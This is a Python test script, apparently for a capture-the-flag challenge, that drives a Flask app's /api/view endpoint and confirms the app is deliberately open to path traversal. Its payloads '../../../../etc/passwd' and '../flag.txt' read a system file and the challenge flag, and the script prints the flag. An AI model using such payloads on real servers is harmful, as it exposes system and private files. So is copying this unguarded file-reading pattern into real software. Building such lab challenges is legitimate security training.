import sys
import os

sys.path.insert(0, os.path.dirname(__file__))

import app

client = app.app.test_client()

# 1. Test lecture document légitime
r_legit = client.get('/api/view?file=guide_s5.txt').get_json()
assert r_legit.get('success') is True, f"Legitimate doc failed: {r_legit}"
assert 'Semestre 5' in r_legit.get('content', '')

# 2. Test Path Traversal / LFI
payload = "../../../../etc/passwd"
r_lfi = client.get(f'/api/view?file={payload}').get_json()
assert r_lfi.get('success') is True, f"Path traversal failed: {r_lfi}"
content = r_lfi.get('content', '')

print("Path Traversal Output snippet:\n", content[:200])
assert 'CTF{' in content and 'd1r3ct0ry_tr4v3rs4l_3tc_p4sswd' in content, f"Flag not found in passwd: {content}"

# 3. Test Path Traversal vers flag.txt
payload_flag = "../flag.txt"
r_flag = client.get(f'/api/view?file={payload_flag}').get_json()
assert r_flag.get('success') is True, f"Path traversal to flag.txt failed: {r_flag}"
assert 'CTF{d1r3ct0ry_tr4v3rs4l_3tc_p4sswd}' in r_flag.get('content', '')

print("SUCCESS: LFI Path Traversal unit test verified perfectly!")
